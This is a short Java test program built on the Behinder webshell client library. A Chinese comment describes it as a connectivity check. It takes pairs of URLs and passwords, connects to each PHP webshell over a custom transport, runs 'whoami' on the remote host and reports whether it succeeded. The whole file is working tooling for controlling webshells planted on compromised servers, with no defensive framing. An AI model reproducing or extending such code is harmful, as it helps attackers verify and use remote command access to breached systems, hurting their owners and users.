import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** wire v2（零字直连）连通性：参数成对 url password
 *  java -cp "...;Behinder.jar" WireTest <url1> <pass1> [<url2> <pass2> ...] */
public class WireTest {
    public static void main(String[] a) throws Exception {
        for (int i = 0; i + 1 < a.length; i += 2) {
            String url = a[i], pass = a[i + 1];
            JSONObject sh = new JSONObject();
            sh.put("url", url);
            sh.put("type", "php");
            sh.put("password", pass);
            sh.put("transProtocolId", 39);
            sh.put("id", 0);
            sh.put("headers", "");
            try {
                ShellService svc = new ShellService(sh);
                boolean ok = svc.doConnect();
                JSONObject r = svc.runCmd("whoami", "C:/");
                String msg = r.optString("msg").trim().replace("\r", "").replace("\n", " ");
                System.out.println(url + " [pass=" + pass + "] -> doConnect=" + ok
                        + " | runCmd=" + r.optString("status") + " msg=[" + msg + "]");
            } catch (Throwable e) {
                System.out.println(url + " [pass=" + pass + "] -> ERROR "
                        + e.getClass().getSimpleName() + ": " + e.getMessage());
            }
        }
    }
}
